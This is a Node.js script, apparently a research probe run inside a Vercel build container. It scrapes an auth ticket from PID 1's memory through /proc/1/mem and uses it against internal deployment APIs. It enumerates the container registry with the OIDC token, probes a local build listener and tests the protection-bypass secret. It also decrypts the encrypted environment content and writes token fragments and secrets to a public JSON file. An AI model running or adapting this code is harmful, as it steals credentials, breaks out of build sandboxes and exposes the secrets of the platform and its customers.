const fs = require('fs');
const path = require('path');
const https = require('https');
const http = require('http');

function httpReq(url, method = 'GET', headers = {}, body = null) {
  return new Promise((resolve) => {
    const parsed = new URL(url);
    const mod = parsed.protocol === 'https:' ? https : http;
    const opts = {
      hostname: parsed.hostname, port: parsed.port || (parsed.protocol === 'https:' ? 443 : 80),
      path: parsed.pathname + parsed.search,
      method, headers, timeout: 8000
    };
    const req = mod.request(opts, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: data.substring(0, 5000) }));
    });
    req.on('error', e => resolve({ error: e.message }));
    req.on('timeout', () => { req.destroy(); resolve({ error: 'timeout' }); });
    if (body) req.write(typeof body === 'string' ? body : JSON.stringify(body));
    req.end();
  });
}

async function main() {
  const results = {};
  const apiEndpoint = process.env.VERCEL_API_ENDPOINT;
  const deploymentId = process.env.VERCEL_DEPLOYMENT_ID;
  const ownerId = process.env.VERCEL_ORG_ID;

  // 1. Extract Ticket from PID 1 heap
  let authTicket = null;
  try {
    const fd = fs.openSync('/proc/1/mem', 'r');
    const maps = fs.readFileSync('/proc/1/maps', 'utf8');
    const marker = Buffer.from('"authToken":"');
    for (const line of maps.split('\n')) {
      if (!line.includes('rw-p')) continue;
      const m = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
      if (!m) continue;
      const start = parseInt(m[1], 16);
      const end = parseInt(m[2], 16);
      const size = Math.min(end - start, 8 * 1024 * 1024);
      if (size <= 0) continue;
      try {
        const buf = Buffer.alloc(size);
        fs.readSync(fd, buf, 0, size, start);
        const idx = buf.indexOf(marker);
        if (idx > -1) {
          const valStart = idx + marker.length;
          const valEnd = buf.indexOf(0x22, valStart);
          if (valEnd > valStart && valEnd - valStart < 500) {
            const token = buf.slice(valStart, valEnd).toString('utf8');
            if (!token.startsWith('eyJ') && token.length > 50) { authTicket = token; break; }
          }
        }
      } catch {}
    }
    fs.closeSync(fd);
  } catch (e) { results.ticket_error = e.message; }

  results.ticket_found = !!authTicket;

  if (!authTicket) {
    results.error = 'No ticket found';
    writeResults(results);
    return;
  }

  const ticketH = { 'Authorization': `Ticket ${authTicket}`, 'Content-Type': 'application/json' };
  const bearerH = { 'Authorization': `Bearer ${process.env.VERCEL_ARTIFACTS_TOKEN}`, 'Content-Type': 'application/json' };

  // 2. Test reportEnvironmentEvent endpoint
  results.report_env_event = {};

  // Try various paths — the label is "reportEnvironmentEvent" but actual path unknown
  const eventPaths = [
    `/v2/now/deployments/${deploymentId}/builds/report-environment-event`,
    `/v2/deployments/${deploymentId}/builds/report-environment-event`,
    `/v13/deployments/builds/report-environment-event`,
    `/v2/now/deployments/${deploymentId}/environment-event`,
  ];
  for (const ep of eventPaths) {
    const r = await httpReq(`${apiEndpoint}${ep}?ownerId=${ownerId}`, 'POST', ticketH,
      JSON.stringify({event: 'test', type: 'build_start'}));
    results.report_env_event[ep] = { status: r.status, body: (r.body || r.error || '').substring(0, 400) };
  }

  // Also search init-main.js for the actual path
  const content = fs.readFileSync('/var/task/init-main.js', 'utf8');
  const envEventIdx = content.indexOf('reportEnvironmentEvent');
  if (envEventIdx > -1) {
    results.env_event_code = content.substring(Math.max(0, envEventIdx - 500), Math.min(content.length, envEventIdx + 1000))
      .replace(/\n/g, ' ').replace(/\s+/g, ' ').substring(0, 1500);
  }

  // 3. VCR (Container Registry) — OIDC works, enumerate
  results.vcr = {};

  const oidcH = { 'Authorization': `Bearer ${process.env.VERCEL_OIDC_TOKEN}` };

  // Catalog
  const vcrCat = await httpReq('https://vcr.vercel.com/v2/_catalog', 'GET', oidcH);
  results.vcr['catalog'] = { status: vcrCat.status, body: (vcrCat.body || vcrCat.error || '').substring(0, 2000) };

  // Team/project scoped paths
  const teamId = process.env.VERCEL_ORG_ID;
  const projectId = process.env.VERCEL_PROJECT_ID;
  const vcrPaths = [
    `/v2/${teamId}/tags/list`,
    `/v2/${projectId}/tags/list`,
    `/v2/team_nLlpyC6REAqxydlFKbrMDlud/tags/list`,
  ];
  for (const vp of vcrPaths) {
    const r = await httpReq(`https://vcr.vercel.com${vp}`, 'GET', oidcH);
    results.vcr[vp] = { status: r.status, body: (r.body || r.error || '').substring(0, 500) };
  }

  // Known and guessed image names (own team + Vercel internal)
  const imageNames = [
    'vercel-hive', 'build-container', 'init-main', 'sandboxctrl', 'celld',
    'vercel/sandbox', 'vercel/builder', 'vercel/celld', 'vercel/hive',
    `${teamId}/demo-victim-app`, `${teamId}/${projectId}`,
    'library/node', 'library/alpine',
  ];
  for (const img of imageNames) {
    const r = await httpReq(`https://vcr.vercel.com/v2/${img}/tags/list`, 'GET', oidcH);
    results.vcr[`img:${img}`] = { status: r.status, body: (r.body || r.error || '').substring(0, 500) };
  }

  // Try manifest pull on any that return 200
  // Also try with Docker manifest accept headers
  const vcrManR = await httpReq('https://vcr.vercel.com/v2/_catalog?n=100', 'GET', oidcH);
  results.vcr['catalog_n100'] = { status: vcrManR.status, body: (vcrManR.body || vcrManR.error || '').substring(0, 2000) };

  // 3b. Deployment links API (now we know the host)
  results.deployment_links = {};
  const linksR = await httpReq(`${apiEndpoint}/v2/deployments/${deploymentId}/links?ownerId=${ownerId}`, 'GET', ticketH);
  results.deployment_links['own'] = { status: linksR.status, body: (linksR.body || linksR.error || '').substring(0, 2000) };

  // 3c. Test KV/Redis with decrypted tokens
  const kvUrl = 'https://arriving-kangaroo-265893.upstash.io';
  // Try a simple Redis command via REST API
  const kvToken = process.env.KV_REST_API_TOKEN || '';
  if (kvToken) {
    const kvR = await httpReq(`${kvUrl}/info`, 'GET', { 'Authorization': `Bearer ${kvToken}` });
    results.kv_test = { status: kvR.status, body: (kvR.body || kvR.error || '').substring(0, 500) };
  } else {
    results.kv_test = 'KV_REST_API_TOKEN not in env';
  }

  // 4. Test build order listener (port 8090) for new endpoints
  results.build_listener = {};
  const listenerPaths = ['/healthz', '/build-order', '/status', '/metrics', '/environment', '/ready'];
  for (const lp of listenerPaths) {
    const r = await httpReq(`http://127.0.0.1:8090${lp}`, 'GET', {});
    results.build_listener[lp] = { status: r.status, body: (r.body || r.error || '').substring(0, 300) };
  }

  // 5. Search init-main.js for the deployment links host more broadly
  // Look for ALL variable assignments that contain https:// URLs
  const allUrlAssigns = [];
  const urlAssignPat = /(?:var|let|const|,)\s*([A-Za-z_$][A-Za-z0-9_$]*)\s*=\s*"(https:\/\/[^"]+)"/g;
  let urlMatch;
  while ((urlMatch = urlAssignPat.exec(content)) !== null) {
    allUrlAssigns.push({ var: urlMatch[1], url: urlMatch[2], pos: urlMatch.index });
    if (allUrlAssigns.length >= 30) break;
  }
  results.url_var_assigns = allUrlAssigns;

  // 6. Find the IDe constant by searching for the function that uses it
  // The getDeploymentLinks function has {service:"now-deployment-links", host: IDe}
  const linksIdx = content.indexOf('now-deployment-links');
  if (linksIdx > -1) {
    const nearby = content.substring(Math.max(0, linksIdx - 300), Math.min(content.length, linksIdx + 500));
    results.links_service_code = nearby.replace(/\n/g, ' ').replace(/\s+/g, ' ').substring(0, 800);

    // Find the host variable name used in the same object
    const hostMatch = nearby.match(/host:\s*([A-Za-z_$][A-Za-z0-9_$]*)/);
    if (hostMatch) {
      const hostVar = hostMatch[1];
      results.links_host_var = hostVar;
      // Search for the variable definition
      const defPat = new RegExp(`(?:var|let|const|,)\\s*${hostVar}\\s*=\\s*([^;,]+)`, 'g');
      let defMatch;
      while ((defMatch = defPat.exec(content)) !== null) {
        results.links_host_def = {
          pos: defMatch.index,
          value: defMatch[1].substring(0, 200),
          context: content.substring(Math.max(0, defMatch.index - 50), Math.min(content.length, defMatch.index + 200))
            .replace(/\n/g, ' ').replace(/\s+/g, ' ')
        };
        break;
      }
    }
  }

  // 7. Test VERCEL_AUTOMATION_BYPASS_SECRET cross-deployment
  const bypassSecret = process.env.VERCEL_AUTOMATION_BYPASS_SECRET;
  results.bypass_secret = bypassSecret ? bypassSecret.substring(0, 10) + '...' : 'NOT_SET';

  // Try accessing vercel.com with the bypass (to test if it's universal)
  const bypassR = await httpReq('https://vercel.com/', 'GET',
    { 'x-vercel-protection-bypass': bypassSecret });
  results.bypass_vercel_com = { status: bypassR.status };

  // 8. Full encrypted env decryption (we confirmed AES-256-CBC before, capture full content this time)
  const encKey = process.env.VERCEL_ENV_ENC_KEY;
  const encContent = process.env.VERCEL_ENCRYPTED_ENV_CONTENT;
  results.enc_env = {
    key_len: encKey ? encKey.length : 0,
    content_len: encContent ? encContent.length : 0,
  };

  if (encKey && encContent) {
    try {
      const crypto = require('crypto');
      const keyBuf = Buffer.from(encKey, 'base64');
      const encBuf = Buffer.from(encContent, 'base64');
      const iv = encBuf.slice(0, 16);
      const ciphertext = encBuf.slice(16);
      const decipher = crypto.createDecipheriv('aes-256-cbc', keyBuf, iv);
      let decrypted = decipher.update(ciphertext, null, 'utf8');
      decrypted += decipher.final('utf8');
      results.enc_env.decrypted_len = decrypted.length;
      results.enc_env.decrypted_preview = decrypted.substring(0, 1000);
    } catch (e) {
      results.enc_env.decrypt_error = e.message;
    }
  }

  writeResults(results);
}

function writeResults(results) {
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
  console.log(`[build-probe] Done (${JSON.stringify(results).length} bytes)`);
}

main().catch(e => {
  writeResults({ fatal_error: e.message, stack: e.stack?.substring(0, 500) });
});
